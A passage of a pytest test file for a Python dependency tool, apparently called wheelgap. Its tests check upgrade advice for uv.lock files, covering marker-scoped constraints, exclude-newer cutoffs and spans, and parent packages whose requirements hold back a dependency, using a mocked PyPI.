            [("<1.3", "python_full_version < '3.14'"), (">=1.0", "python_full_version >= '3.14'")],
            " (within your pyproject.toml constraint fixme>=1.0)",
        ),
        ([("<1.3", "python_full_version >= '3.14'")], " (needs pyproject.toml's fixme<1.3 relaxed)"),
        ([("<1.3", "sys_platform == 'win32'"), (">=1.0", None)], " (needs pyproject.toml's fixme<1.3 relaxed)"),
        ([("<1.3", "extra == 'old'")], " (needs pyproject.toml's fixme<1.3 relaxed)"),  # uv locks every extra
        ([("<1.3", "sys_platform == 'linux'")], ""),  # no requirement applies on Windows: nothing to go by
        ([("<1.3", "platform_release == '6.1'")], ""),  # a marker the target can't decide: no answer
        ([("<1.3", "platform_release == '6.1'"), (">=1.0", None)], ""),
    ],
)
def test_fix_uv_lock_constraint_applies_only_where_its_marker_holds(
    capsys, fake_pypi, gap_wheels, tmp_path, requires, said
):
    dist = ", ".join(
        '{ name = "fixme"' + f', specifier = "{spec}"' + (f', marker = "{marker}"' if marker else "") + " }"
        for spec, marker in requires
    )
    lock = fixme_uv_lock(">=1.0").replace(
        'requires-dist = [{ name = "fixme", specifier = ">=1.0" }]', f"requires-dist = [{dist}]"
    )
    (tmp_path / "uv.lock").write_text(lock, encoding="utf-8")
    _, out, _ = run(capsys, str(tmp_path / "uv.lock"), "-p", "3.14t", "-t", "win-arm64", "--fix")
    assert f"  fixme 1.0 -> 1.3: win-arm64{said}\n" in out
    _, data, _ = gap_wheels_json(capsys, str(tmp_path / "uv.lock"), "-p", "3.14t", "-t", "win-arm64", "--fix")
    constraint = data["packages"][0]["fix"]["win-arm64"]["constraint"]
    assert (constraint is None) == (not said)
    if constraint is not None:
        assert constraint["allows"] == ("within" in said)


def test_fix_uv_may_fork_when_the_blocking_requirement_doesnt_apply(capsys, fake_pypi, gap_wheels, tmp_path):
    # pyfork<2 only below Python 3.14: it doesn't hold 2.0 back on 3.14, so uv may still fork (#823).
    lock = pyfork_uv_lock().replace(
        'dependencies = [{ name = "pyfork" }]\n',
        'dependencies = [{ name = "pyfork" }]\n\n[package.metadata]\n'
        'requires-dist = [{ name = "pyfork", specifier = "<2", marker = "python_full_version < \'3.14\'" }]\n',
    )
    (tmp_path / "uv.lock").write_text(lock, encoding="utf-8")
    _, out, _ = run(capsys, str(tmp_path / "uv.lock"), "-p", "3.13,3.14", "-t", "linux-x86_64", "--fix")
    assert "Maybe, with uv:\n  pyfork 1.0: " in out and "leaves out" not in out


CUTLIB = {
    "1.0": [{"filename": "cutlib-1.0.tar.gz", "upload_time_iso_8601": "2024-01-01T00:00:00Z"}],
    "1.1": [{"filename": "cutlib-1.1.tar.gz", "upload_time_iso_8601": "2024-07-01T00:00:00Z"}],
    "2.0": [
        {
            "filename": "cutlib-2.0-cp313-cp313-manylinux_2_17_x86_64.whl",
            "upload_time_iso_8601": "2024-08-18T10:00:00Z",
        },
        {"filename": "cutlib-2.0.tar.gz", "upload_time_iso_8601": "2024-08-18T12:00:00Z"},
    ],
}


def cutlib_uv_lock(options):
    return (
        f'version = 1\nrequires-python = ">=3.13"\n\n{options}\n'
        '[[package]]\nname = "app"\nversion = "0"\nsource = { editable = "." }\n'
        'dependencies = [{ name = "cutlib" }]\n\n'
        '[[package]]\nname = "cutlib"\nversion = "1.0"\nsource = { registry = "https://pypi.org/simple" }\n'
        'sdist = { url = "https://files.example/cutlib-1.0.tar.gz" }\n'
    )


@pytest.mark.parametrize(
    "options,setting",
    [
        ('[options]\nexclude-newer = "2024-08-01T00:00:00Z"\n', "exclude-newer"),
        (
            '[options]\nexclude-newer = "2030-01-01T00:00:00Z"\n\n'
            '[options.exclude-newer-package]\nCutLib = "2024-08-01T00:00:00Z"\n',
            "exclude-newer-package CutLib",
        ),
    ],
)
def test_fix_says_a_release_past_exclude_newer_needs_the_cutoff_moved(
    capsys, fake_pypi, gap_wheels, tmp_path, monkeypatch, options, setting
):
    # #822: 2.0 has the wheel but was uploaded after the lock's exclude-newer, so uv lock can't pick it as it stands.
    monkeypatch.setitem(FAKE_INDEX, "cutlib", CUTLIB)
    (tmp_path / "uv.lock").write_text(cutlib_uv_lock(options), encoding="utf-8")
    args = [str(tmp_path / "uv.lock"), "-p", "3.13", "-t", "linux-x86_64", "--fix"]
    _, out, _ = run(capsys, *args)
    assert (
        f"  cutlib 1.0 -> 2.0: linux-x86_64 (needs uv's {setting} moved past 2024-08-18T12:00:00Z)\n"
        f"First move uv's {setting} (2024-08-01T00:00:00Z) past 2024-08-18T12:00:00Z: cutlib==2.0 was uploaded after "
        "its cutoff, so uv can't pick it before that.\n"
        f"In {tmp_path}, run uv lock --upgrade-package cutlib, then uv sync"
    ) in out
    _, data, _ = gap_wheels_json(capsys, *args)
    cell = data["packages"][0]["fix"]["linux-x86_64"]
    assert cell["version"] == "2.0" and cell["how"].startswith(f"First move uv's {setting} ")
    assert cell["exclude_newer"] == {
        "setting": setting,
        "cutoff": "2024-08-01T00:00:00Z",
        "span": None,
        "move_past": "2024-08-18T12:00:00Z",
    }


@pytest.mark.parametrize(
    "options",
    [
        "",
        '[options]\nexclude-newer = "2024-09-01T00:00:00Z"\n',
        '[options]\nexclude-newer = "2024-08-01T00:00:00Z"\n\n[options.exclude-newer-package]\ncutlib = false\n',
    ],
)
def test_fix_upgrade_within_exclude_newer_needs_no_move(capsys, fake_pypi, gap_wheels, tmp_path, monkeypatch, options):
    monkeypatch.setitem(FAKE_INDEX, "cutlib", CUTLIB)
    (tmp_path / "uv.lock").write_text(cutlib_uv_lock(options), encoding="utf-8")
    args = [str(tmp_path / "uv.lock"), "-p", "3.13", "-t", "linux-x86_64", "--fix"]
    _, out, _ = run(capsys, *args)
    assert "  cutlib 1.0 -> 2.0: linux-x86_64\n" in out and "First move" not in out
    _, data, _ = gap_wheels_json(capsys, *args)
    assert data["packages"][0]["fix"]["linux-x86_64"]["exclude_newer"] is None


@pytest.mark.parametrize(
    "options,setting",
    [
        ('[options]\nexclude-newer = "last week-ish"\n', "the exclude-newer"),
        ("[options.exclude-newer-package]\nCutLib = { since = 3 }\n", "the exclude-newer-package for CutLib"),
        ('[options]\nexclude-newer-span = "P3Q"\n', "the exclude-newer"),
    ],
)
def test_fix_looks_nothing_up_when_the_locks_exclude_newer_cant_be_read(
    capsys, fake_pypi, gap_wheels, tmp_path, monkeypatch, options, setting
):
    monkeypatch.setitem(FAKE_INDEX, "cutlib", CUTLIB)
    (tmp_path / "uv.lock").write_text(cutlib_uv_lock(options), encoding="utf-8")
    _, out, _ = run(capsys, str(tmp_path / "uv.lock"), "-p", "3.13", "-t", "linux-x86_64", "--fix")
    assert (
        f"Newer releases of cutlib weren't looked up: wheelgap can't read {setting} that uv recorded in uv.lock.\n"
        in out
    )
    assert not [url for url in fake_pypi if url.endswith("/cutlib/json")]


# numpy as PyPI has it, for the real locks in tests/fixtures/uvspan and uvspanpackage (uv 0.13.1, numpy pinned at
# 1.26.4, which has no cp313 wheel): 2.1.0 is the first release with one, uploaded after an 850-day cutoff.
SPAN_NUMPY = {
    "1.26.4": [{"filename": "numpy-1.26.4.tar.gz", "upload_time_iso_8601": "2024-02-06T00:26:44Z"}],
    "2.0.1": [{"filename": "numpy-2.0.1.tar.gz", "upload_time_iso_8601": "2024-07-21T13:58:00Z"}],
    "2.1.0": [
        {
            "filename": "numpy-2.1.0-cp313-cp313-manylinux_2_17_x86_64.whl",
            "upload_time_iso_8601": "2024-08-18T21:00:00Z",
        },
        {"filename": "numpy-2.1.0.tar.gz", "upload_time_iso_8601": "2024-08-18T22:13:47Z"},
    ],
}


@pytest.mark.parametrize(
    "folder,setting",
    [
        # [options] exclude-newer-span = "P850D", from exclude-newer = "850 days"
        ("uvspan", "exclude-newer"),
        # [options.exclude-newer-package] numpy = { timestamp = "0001-01-01T00:00:00Z", span = "P850D" }
        ("uvspanpackage", "exclude-newer-package numpy"),
    ],
)
def test_fix_reads_the_durations_uv_records_in_a_lock(
    capsys, fake_pypi, gap_wheels, fixtures, monkeypatch, folder, setting
):
    # A duration counts back from the time uv locks: the output names it, never the time it gives this run (#822).
    from datetime import UTC, datetime

    from wheelgap import cutoff

    monkeypatch.setitem(FAKE_INDEX, "numpy", SPAN_NUMPY)
    monkeypatch.setattr(cutoff, "current_time", lambda: datetime(2026, 11, 28, tzinfo=UTC))  # 850 days: 2024-07-31
    args = [str(fixtures / folder / "uv.lock"), "-p", "3.13", "-t", "linux-x86_64", "--fix"]
    _, out, _ = run(capsys, *args)
    assert (
        "  numpy 1.26.4 -> 2.1.0: linux-x86_64 (within your pyproject.toml constraint numpy>=1.26; "
        f"needs uv's {setting} span (P850D) shortened, or set to a time past 2024-08-18T22:13:47Z)\n"
        f"First shorten uv's {setting} span (P850D), or set it to a time past 2024-08-18T22:13:47Z: "
        "numpy==2.1.0 was uploaded after its cutoff, so uv can't pick it before that.\n"
    ) in out
    assert "2024-07-31" not in out
    _, data, _ = gap_wheels_json(capsys, *args)
    cell = data["packages"][0]["fix"]["linux-x86_64"]
    assert cell["exclude_newer"] == {
        "setting": setting,
        "cutoff": None,
        "span": "P850D",
        "move_past": "2024-08-18T22:13:47Z",
    }
    assert "2024-07-31" not in cell["how"]
    # A shorter duration reaches 2.1.0: within the cutoff, nothing to move.
    monkeypatch.setattr(cutoff, "current_time", lambda: datetime(2026, 12, 20, tzinfo=UTC))
    _, out, _ = run(capsys, *args)
    assert "  numpy 1.26.4 -> 2.1.0: linux-x86_64 (within your pyproject.toml constraint numpy>=1.26)\n" in out


def test_fix_on_a_pyproject_applies_its_exclude_newer(capsys, fake_pypi, gap_wheels, tmp_path, monkeypatch):
    monkeypatch.setitem(FAKE_INDEX, "cutlib", CUTLIB)
    (tmp_path / "pyproject.toml").write_text(
        '[project]\nname = "app"\nversion = "0"\ndependencies = ["cutlib>=1.0"]\n\n'
        '[tool.uv]\nexclude-newer = "2024-08-01T00:00:00Z"\n',
        encoding="utf-8",
    )
    _, out, _ = run(capsys, str(tmp_path / "pyproject.toml"), "-p", "3.13", "-t", "linux-x86_64", "--fix")
    assert (
        "  cutlib 1.1 -> 2.0: linux-x86_64 (within your pyproject.toml constraint cutlib>=1.0; needs uv's "
        "exclude-newer moved past 2024-08-18T12:00:00Z)\n"
        "First move uv's exclude-newer (2024-08-01T00:00:00Z) past 2024-08-18T12:00:00Z:"
    ) in out
    assert "change the requirements" not in out  # its range already allows 2.0: only the cutoff holds it back


@pytest.mark.parametrize("order", [1, -1])
def test_fix_constraint_note_is_per_target(capsys, fake_pypi, gap_wheels, tmp_path, monkeypatch, order):
    # permark<2 on Windows, permark>=1 elsewhere: one note for both targets was right for one of them only (#823).
    monkeypatch.setitem(
        FAKE_INDEX,
        "permark",
        {
            "1.0": ["permark-1.0.tar.gz"],
            "2.0": ["permark-2.0-cp314-cp314t-win_arm64.whl", "permark-2.0-cp314-cp314t-musllinux_1_2_x86_64.whl"],
        },
    )
    dist = [
        '{ name = "permark", specifier = "<2", marker = "sys_platform == \'win32\'" }',
        '{ name = "permark", specifier = ">=1", marker = "sys_platform != \'win32\'" }',
    ][::order]
    lock = fixme_uv_lock(">=1.0").replace("fixme", "permark")
    lock = lock.replace(
        'requires-dist = [{ name = "permark", specifier = ">=1.0" }]', f"requires-dist = [{', '.join(dist)}]"
    )
    (tmp_path / "uv.lock").write_text(lock, encoding="utf-8")
    targets = ",".join(["musl-x86_64", "win-arm64"][::order])
    _, out, _ = run(capsys, str(tmp_path / "uv.lock"), "-p", "3.14t", "-t", targets, "--fix")
    assert "  permark 1.0 -> 2.0: musl-x86_64 (within your pyproject.toml constraint permark>=1)\n" in out
    assert "  permark 1.0 -> 2.0: win-arm64 (needs pyproject.toml's permark<2 relaxed)\n" in out


def test_fix_says_first_move_once_for_every_cutoff_setting(capsys, fake_pypi, gap_wheels, tmp_path, monkeypatch):
    from datetime import UTC, datetime

    from wheelgap import cutoff

    monkeypatch.setitem(FAKE_INDEX, "cutlib", CUTLIB)
    monkeypatch.setitem(
        FAKE_INDEX,
        "cutlib2",
        {v: [{**f, "filename": f["filename"].replace("cutlib", "cutlib2")} for f in fs] for v, fs in CUTLIB.items()},
    )
    monkeypatch.setattr(cutoff, "current_time", lambda: datetime(2024, 8, 10, tzinfo=UTC))
    lock = cutlib_uv_lock(
        '[options]\nexclude-newer = "2024-08-01T00:00:00Z"\n\n'
        '[options.exclude-newer-package]\ncutlib2 = { timestamp = "0001-01-01T00:00:00Z", span = "P3D" }\n'
    )
    lock = lock.replace(
        'dependencies = [{ name = "cutlib" }]', 'dependencies = [{ name = "cutlib" }, { name = "cutlib2" }]'
    )
    lock += lock[lock.index('[[package]]\nname = "cutlib"') :].replace("cutlib", "cutlib2")
    (tmp_path / "uv.lock").write_text(lock, encoding="utf-8")
    _, out, _ = run(capsys, str(tmp_path / "uv.lock"), "-p", "3.13", "-t", "linux-x86_64", "--fix")
    assert out.count("First ") == 1
    assert (
        "First move uv's exclude-newer (2024-08-01T00:00:00Z) past 2024-08-18T12:00:00Z, and shorten uv's "
        "exclude-newer-package cutlib2 span (P3D), or set it to a time past 2024-08-18T12:00:00Z: cutlib==2.0, "
        "cutlib2==2.0 were uploaded after their cutoff, so uv can't pick them before that.\n"
    ) in out
    assert "2024-08-07" not in out  # the time P3D gives this run


@pytest.mark.parametrize(
    "line,what", [("x", "requirements"), ("x>=1", "requirements"), ("x==1", "pins"), ("x==1.*", "requirements")]
)
def test_fix_deps_says_pins_only_for_a_line_that_pins(line, what):
    # --deps resolves every line to one release; a bare name or a range is still not a pin to change.
    target = build_targets(["3.14t"], ["win-arm64"])[0]
    source = Source("requirements.txt", kind="requirements", specs=[line], deps_paths={target: {}})
    cell = fix.Cell(Row(Package("x", "1"), {target: Status.SOURCE}), target, source, fix.UPGRADE, "2")
    assert fix.how(source, [cell]) == [f"In requirements.txt, change the {what} to x==2."]


class MetadataFiles:
    """Wheel metadata files (PEP 658) served through pypi.fetch_text: .files maps a file name on
    files.pythonhosted.org to its bytes (or an exception to raise; any other name or host is a 404), .calls lists the
    URLs asked for and .options each request's (timeout, attempts, deadline)."""

    def __init__(self):
        self.files: dict[str, object] = {}
        self.calls: list[str] = []
        self.options: list[tuple[float, int, float | None]] = []


@pytest.fixture
def meta(monkeypatch):
    served = MetadataFiles()

    def fetch_text(url, max_bytes, timeout=20.0, attempts=4, deadline=None):
        served.calls.append(url)
        served.options.append((timeout, attempts, deadline))
        host, _, path = url.removeprefix("https://").partition("/")
        body = served.files.get(path.rpartition("/")[2]) if host == "files.pythonhosted.org" else None
        if body is None:
            raise urllib.error.HTTPError(url, 404, "Not Found", {}, None)  # type: ignore[arg-type]
        if isinstance(body, BaseException):
            raise body
        return body.decode()  # type: ignore[attr-defined]

    monkeypatch.setattr(pypi, "fetch_text", fetch_text)
    return served


PYPI_FILES = "https://files.pythonhosted.org/packages/ab/cd"
PARENT_WHEEL = "parentpkg-1.0-py3-none-any.whl"
CHILD_RELEASES = {
    "1.0": ["childpkg-1.0.tar.gz"],
    "2.0": [
        "childpkg-2.0-cp313-cp313-win_arm64.whl",
        "childpkg-2.0-cp313-cp313-musllinux_1_2_x86_64.whl",
        "childpkg-2.0.tar.gz",
    ],
}


def metadata(*requires, name="parentpkg", version="1.0"):
    """A wheel's METADATA file (PEP 658), as files.pythonhosted.org serves it."""
    lines = [
        "Metadata-Version: 2.1",
        f"Name: {name}",
        f"Version: {version}",
        *(f"Requires-Dist: {r}" for r in requires),
    ]
    return ("\n".join(lines) + "\n").encode()


def held_lock(
    app_deps='[{ name = "parentpkg" }]',
    app_requires='[{ name = "parentpkg", specifier = "==1.0" }]',
    parent_source='{ registry = "https://pypi.org/simple" }',
    parent_wheels=f'[{{ url = "{PYPI_FILES}/{PARENT_WHEEL}" }}]',
    parent_extra="",
    tail="",
):
    """app -> parentpkg 1.0 -> childpkg 1.0, which only has an sdist; childpkg 2.0 has the wheels (CHILD_RELEASES).
    By default the app pins parentpkg==1.0, so a hold on childpkg can't be lifted by upgrading parentpkg (#687)."""
    return (
        'version = 1\nrequires-python = ">=3.13"\n\n'
        '[[package]]\nname = "app"\nversion = "0.1.0"\nsource = { editable = "." }\n'
        f"dependencies = {app_deps}\n"
        + (f"\n[package.metadata]\nrequires-dist = {app_requires}\n" if app_requires is not None else "")
        + "\n"
        f'[[package]]\nname = "parentpkg"\nversion = "1.0"\nsource = {parent_source}\n'
        'dependencies = [{ name = "childpkg" }]\n'
        + (f"wheels = {parent_wheels}\n" if parent_wheels is not None else "")
        + parent_extra
        + '\n[[package]]\nname = "childpkg"\nversion = "1.0"\n'
        'source = { registry = "https://pypi.org/simple" }\n'
        f'sdist = {{ url = "{PYPI_FILES}/childpkg-1.0.tar.gz" }}\n' + tail
    )


HELD_WIN = "childpkg 1.0: another package's requirement on it rules out the newer release with a wheel for win-arm64"
PARENT_NEW_WHEEL = "parentpkg-2.0-py3-none-any.whl"


def on_pypi(filename, **more):
    """A release file as PyPI's JSON lists it, on files.pythonhosted.org (where a wheel's metadata is fetched)."""
    return {"filename": filename, "url": f"{PYPI_FILES}/{filename}", **more}


def parent_on_pypi(monkeypatch, meta, *requires, releases=None):
    """parentpkg's releases on PyPI (#687): by default 1.0 (the locked one) and 2.0, whose wheel's METADATA requires
    `requires` (default childpkg>=1, which lets childpkg 2.0 in). Locked 1.0's own pin is the caller's."""
    monkeypatch.setitem(
        FAKE_INDEX,
        "parentpkg",
        releases or {"1.0": [on_pypi(PARENT_WHEEL)], "2.0": [on_pypi(PARENT_NEW_WHEEL)]},
    )
    meta.files[PARENT_NEW_WHEEL + ".metadata"] = metadata(*(requires or ("childpkg>=1",)), version="2.0")
    child_on_pypi(monkeypatch, meta)


def child_on_pypi(monkeypatch, meta):
    """childpkg's releases (as FAKE_INDEX has them) on PyPI's file host, each wheel's METADATA requiring nothing unless
    the test set one: #914 reads the requirements of the release childpkg lands on."""
    child = {
        v: [on_pypi(f) if isinstance(f, str) else f for f in files]
        for v, files in FAKE_INDEX.get("childpkg", {}).items()
    }
    monkeypatch.setitem(FAKE_INDEX, "childpkg", child)
    for v, files in child.items():
        for f in files:
            if f["filename"].endswith(".whl"):
                meta.files.setdefault(f["filename"] + ".metadata", metadata(name="childpkg", version=v))


def test_fix_uv_lock_held_back_by_locked_parent(capsys, fake_pypi, meta, gap_wheels, tmp_path, monkeypatch):
    # A locked parent's exact pin on a transitive dependency rules out upgrading that child (#840): read from the
    # METADATA of the parent's own wheel on files.pythonhosted.org, never from PyPI's JSON.
    monkeypatch.setitem(FAKE_INDEX, "childpkg", CHILD_RELEASES)
    meta.files[PARENT_WHEEL + ".metadata"] = metadata("childpkg==1.0")
    (tmp_path / "uv.lock").write_text(held_lock(), encoding="utf-8")
    _, out, err = run(capsys, str(tmp_path / "uv.lock"), "-p", "3.13", "-t", "win-arm64", "--fix")
    assert "uv lock --upgrade-package childpkg" not in out
    assert (
        f"{HELD_WIN} (its 2.0 has the wheel, but parentpkg requires childpkg==1.0: upgrade or relax parentpkg first)"
    ) in out
    assert meta.calls == [f"{PYPI_FILES}/{PARENT_WHEEL}.metadata"]
    timeout, attempts, deadline = meta.options[0]  # bounded: tried once, within suggest's limits
    assert attempts == 1 and timeout <= suggest.TIMEOUT and deadline is not None
    assert not [u for u in fake_pypi if "/parentpkg/" in u]
    assert "couldn't read the requirements" not in err
    _, data, _ = gap_wheels_json(capsys, str(tmp_path / "uv.lock"), "-p", "3.13", "-t", "win-arm64", "--fix")
    child = next(p for p in data["packages"] if p["name"] == "childpkg")
    assert child["fix"]["win-arm64"] == {
        "kind": "none",
        "reason": "held_back",
        "abi3_only": False,
        "build_packages": None,
    }


def test_fix_uv_lock_held_back_overrides(capsys, fake_pypi, meta, gap_wheels, tmp_path, monkeypatch):
    # uv takes a [manifest] override's range in place of every package's requirement: the upgrade stands, unread.
    monkeypatch.setitem(FAKE_INDEX, "childpkg", CHILD_RELEASES)
    meta.files[PARENT_WHEEL + ".metadata"] = metadata("childpkg==1.0")
    lock = held_lock(tail='\n[manifest]\noverrides = [{ name = "childpkg" }]\n')
    (tmp_path / "uv.lock").write_text(lock, encoding="utf-8")
    _, out, _ = run(capsys, str(tmp_path / "uv.lock"), "-p", "3.13", "-t", "win-arm64", "--fix")
    assert "childpkg 1.0 -> 2.0: win-arm64" in out
    assert "uv lock --upgrade-package childpkg" in out
    assert not [u for u in meta.calls if u.endswith(".metadata")]


@pytest.mark.parametrize(
    "body,why",
    [
        (None, "HTTP 404"),  # no metadata file
        (urllib.error.URLError("refused"), "no usable answer"),
        (b"<html>captive portal</html>\n", "no usable answer"),  # 200, but no Metadata-Version: not a metadata file
    ],
)
def test_fix_uv_lock_held_back_unread_metadata_says_so(
    capsys, fake_pypi, meta, gap_wheels, tmp_path, monkeypatch, body, why
):
    # A parent whose wheel's metadata can't be read is never claimed to hold the package back, nor read from PyPI's
    # JSON instead (it's read from the release's first upload, which may not be that wheel): the upgrade line stays,
    # with a note that says what couldn't be checked.
    monkeypatch.setitem(FAKE_INDEX, "childpkg", CHILD_RELEASES)
    if body is not None:
        meta.files[PARENT_WHEEL + ".metadata"] = body
    (tmp_path / "uv.lock").write_text(held_lock(), encoding="utf-8")
    _, out, err = run(capsys, str(tmp_path / "uv.lock"), "-p", "3.13", "-t", "win-arm64", "--fix")
    assert "rules out the newer release" not in out
    assert "childpkg 1.0 -> 2.0: win-arm64" in out
    assert (
        f"wheelgap: note: --fix couldn't read the requirements of 1 locked package (parentpkg ({why})), so it can't "
        "say whether it holds an upgrade back"
    ) in err
    assert not [u for u in fake_pypi if "/parentpkg/" in u]
    assert cache.load_metadata(pypi.index_url(), f"{PYPI_FILES}/{PARENT_WHEEL}.metadata") is None


def test_fix_uv_lock_held_back_markers_and_extras(capsys, fake_pypi, meta, gap_wheels, tmp_path, monkeypatch):
    # The parent's requirements under their markers, on each target, with the extras the lock installs it with:
    # `childpkg<2; extra == "strict"` holds only once an edge asks for parentpkg[strict].
    monkeypatch.setitem(FAKE_INDEX, "childpkg", CHILD_RELEASES)
    meta.files[PARENT_WHEEL + ".metadata"] = metadata(
        'childpkg==1.0; sys_platform == "win32"',
        'childpkg>=1; sys_platform != "win32"',
        'childpkg<2; extra == "strict"',
    )
    strict = '\n[package.optional-dependencies]\nstrict = [{ name = "childpkg" }]\n'
    targets = ("-p", "3.13", "-t", "win-arm64,musl-x86_64", "--fix")
    (tmp_path / "uv.lock").write_text(held_lock(parent_extra=strict), encoding="utf-8")
    _, out, _ = run(capsys, str(tmp_path / "uv.lock"), *targets)
    assert f"{HELD_WIN} (its 2.0 has the wheel, but parentpkg requires childpkg==1.0:" in out
    assert "childpkg 1.0 -> 2.0: musl-x86_64" in out  # no extra asked for: childpkg>=1 there

    lock = held_lock(app_deps='[{ name = "parentpkg", extra = ["strict"] }]', parent_extra=strict)
    (tmp_path / "uv.lock").write_text(lock, encoding="utf-8")
    _, out, _ = run(capsys, str(tmp_path / "uv.lock"), *targets)
    assert "childpkg 1.0 -> 2.0" not in out
    assert "the newer release with a wheel for musl-x86_64" in out or "for win-arm64, musl-x86_64" in out
    assert "parentpkg requires childpkg>=1,<2" in out


def test_fix_uv_lock_held_back_forked_parent(capsys, fake_pypi, meta, gap_wheels, tmp_path, monkeypatch):
    # uv locked parentpkg 1.0 (which pins childpkg==1.0) for Python 3.12 only, and 2.0 for 3.13: on 3.13 the 1.0
    # pin holds nothing back.
    monkeypatch.setitem(FAKE_INDEX, "childpkg", CHILD_RELEASES)
    meta.files[PARENT_WHEEL + ".metadata"] = metadata("childpkg==1.0")
    meta.files["parentpkg-2.0-py3-none-any.whl.metadata"] = metadata("childpkg>=1", version="2.0")
    lock = (
        'version = 1\nrequires-python = ">=3.12"\n'
        "resolution-markers = [\"python_full_version >= '3.13'\", \"python_full_version < '3.13'\"]\n\n"
        '[[package]]\nname = "app"\nversion = "0.1.0"\nsource = { editable = "." }\n'
        "dependencies = [\n"
        '    { name = "parentpkg", version = "1.0", marker = "python_full_version < \'3.13\'" },\n'
        '    { name = "parentpkg", version = "2.0", marker = "python_full_version >= \'3.13\'" },\n]\n\n'
        '[[package]]\nname = "parentpkg"\nversion = "1.0"\nsource = { registry = "https://pypi.org/simple" }\n'
        "resolution-markers = [\"python_full_version < '3.13'\"]\n"
        'dependencies = [{ name = "childpkg" }]\n'
        f'wheels = [{{ url = "{PYPI_FILES}/{PARENT_WHEEL}" }}]\n\n'
        '[[package]]\nname = "parentpkg"\nversion = "2.0"\nsource = { registry = "https://pypi.org/simple" }\n'
        "resolution-markers = [\"python_full_version >= '3.13'\"]\n"
        'dependencies = [{ name = "childpkg" }]\n'
        f'wheels = [{{ url = "{PYPI_FILES}/parentpkg-2.0-py3-none-any.whl" }}]\n\n'
        '[[package]]\nname = "childpkg"\nversion = "1.0"\nsource = { registry = "https://pypi.org/simple" }\n'
        f'sdist = {{ url = "{PYPI_FILES}/childpkg-1.0.tar.gz" }}\n'
    )
    (tmp_path / "uv.lock").write_text(lock, encoding="utf-8")
    _, out, _ = run(capsys, str(tmp_path / "uv.lock"), "-p", "3.13", "-t", "win-arm64", "--fix")
    assert "rules out the newer release" not in out
    assert "childpkg 1.0 -> 2.0: win-arm64" in out
    assert f"{PYPI_FILES}/{PARENT_WHEEL}.metadata" not in meta.calls


@pytest.mark.parametrize(
    "requirement,held",
    [
        ("childpkg!=2.0", False),  # 2.0 is out, but 2.1 also has the wheel and is allowed
        ("childpkg!=2.0,<2.1", True),  # every release with the wheel is out (as packaging writes the set)
    ],
)
def test_fix_uv_lock_held_back_only_when_every_release_is_out(
    capsys, fake_pypi, meta, gap_wheels, tmp_path, monkeypatch, requirement, held
):
    releases = {**CHILD_RELEASES, "2.1": ["childpkg-2.1-cp313-cp313-win_arm64.whl", "childpkg-2.1.tar.gz"]}
    monkeypatch.setitem(FAKE_INDEX, "childpkg", releases)
    meta.files[PARENT_WHEEL + ".metadata"] = metadata(requirement)
    (tmp_path / "uv.lock").write_text(held_lock(), encoding="utf-8")
    _, out, _ = run(capsys, str(tmp_path / "uv.lock"), "-p", "3.13", "-t", "win-arm64", "--fix")
    assert (HELD_WIN in out) is held
    assert (f"parentpkg requires {requirement}:" in out) is held
    assert ("childpkg 1.0 -> 2.0: win-arm64" in out) is not held


@pytest.mark.parametrize(
    "registry,url",
    [
        ("https://pypi.org/simple", f"https://files.example/{PARENT_WHEEL}"),  # a file host that isn't PyPI's
        ("https://pypi.org/simple", f"http://files.pythonhosted.org/packages/ab/cd/{PARENT_WHEEL}"),
        ("https://pypi.example/simple", f"{PYPI_FILES}/{PARENT_WHEEL}"),  # another index
    ],
)
def test_fix_uv_lock_held_back_reads_pypi_files_only(
    capsys, fake_pypi, meta, gap_wheels, tmp_path, monkeypatch, registry, url
):
    # A parent's metadata is fetched only from files.pythonhosted.org, for a package from PyPI: nothing else gets
    # its name, and without its requirements there's no claim.
    monkeypatch.setitem(FAKE_INDEX, "childpkg", CHILD_RELEASES)
    meta.files[PARENT_WHEEL + ".metadata"] = metadata("childpkg==1.0")
    lock = held_lock(parent_source=f'{{ registry = "{registry}" }}', parent_wheels=f'[{{ url = "{url}" }}]')
    (tmp_path / "uv.lock").write_text(lock, encoding="utf-8")
    _, out, err = run(capsys, str(tmp_path / "uv.lock"), "-p", "3.13", "-t", "win-arm64", "--fix")
    assert "rules out the newer release" not in out
    assert "childpkg 1.0 -> 2.0: win-arm64" in out
    assert not [u for u in meta.calls if u.endswith(".metadata")]
    assert not [u for u in fake_pypi if "/parentpkg" in u]
    assert "couldn't read the requirements" not in err


def test_fix_uv_lock_held_back_by_a_source_tree(capsys, fake_pypi, meta, gap_wheels, tmp_path, monkeypatch):
    # A path dependency's requirements are in the lock ([package.metadata] requires-dist): read there, no request.
    monkeypatch.setitem(FAKE_INDEX, "childpkg", CHILD_RELEASES)
    tree = '\n[package.metadata]\nrequires-dist = [{ name = "childpkg", specifier = "==1.0" }]\n'
    lock = held_lock(parent_source='{ directory = "libs/parentpkg" }', parent_wheels=None, parent_extra=tree)
    (tmp_path / "uv.lock").write_text(lock, encoding="utf-8")
    _, out, _ = run(capsys, str(tmp_path / "uv.lock"), "-p", "3.13", "-t", "win-arm64", "--fix")
    assert f"{HELD_WIN} (its 2.0 has the wheel, but parentpkg requires childpkg==1.0:" in out
    assert not [u for u in meta.calls if u.endswith(".metadata")]
    assert not [u for u in fake_pypi if "/parentpkg" in u]


@pytest.mark.parametrize(
    "files,held", [(["parentpkg-1.0.tar.gz"], True), ([PARENT_WHEEL, "parentpkg-1.0.tar.gz"], False)]
)
def test_fix_uv_lock_held_back_json_only_without_wheels(
    capsys, fake_pypi, meta, gap_wheels, tmp_path, monkeypatch, files, held
):
    # A parent the lock lists no wheel for: PyPI's JSON requires_dist counts only when the release has no wheel at
    # all (else it's read from whichever file was uploaded first, and a wheel's metadata is what pip and uv read).
    monkeypatch.setitem(FAKE_INDEX, "childpkg", CHILD_RELEASES)
    monkeypatch.setitem(FAKE_INDEX, "parentpkg", {"1.0": files})
    served = pypi.fetch_json

    def with_requires(url, *args, **kwargs):
        data = served(url, *args, **kwargs)
        if url.endswith("/parentpkg/1.0/json"):
            data["info"]["requires_dist"] = ["childpkg==1.0"]
        return data

    monkeypatch.setattr(pypi, "fetch_json", with_requires)
    lock = held_lock(parent_wheels=None, parent_extra=f'sdist = {{ url = "{PYPI_FILES}/parentpkg-1.0.tar.gz" }}\n')
    (tmp_path / "uv.lock").write_text(lock, encoding="utf-8")
    _, out, _ = run(capsys, str(tmp_path / "uv.lock"), "-p", "3.13", "-t", "win-arm64", "--fix")
    assert f"{pypi.index_url()}/parentpkg/1.0/json" in fake_pypi
    assert (HELD_WIN in out) is held
    assert ("childpkg 1.0 -> 2.0: win-arm64" in out) is not held


@pytest.mark.parametrize(
